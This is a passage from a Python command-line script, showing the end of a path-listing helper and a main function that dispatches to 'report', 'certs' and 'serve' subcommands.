        y = "/".join(parts[:7])
        if y not in out:
            out.append(y)
    if stores:
        out.append(f"({len(stores)} store folders named by their identifiers)")
    return out


def main() -> int:
    if len(sys.argv) == 3 and sys.argv[1] == "report":
        report(Path(sys.argv[2]))
        return 0
    if len(sys.argv) != 3 or sys.argv[1] not in ("certs", "serve"):
        print(__doc__, file=sys.stderr)
        return 2
    run = Path(sys.argv[2])
    if sys.argv[1] == "certs":
        make_certs(run)
    else:
        serve(run)
    return 0


if __name__ == "__main__":
    sys.exit(main())
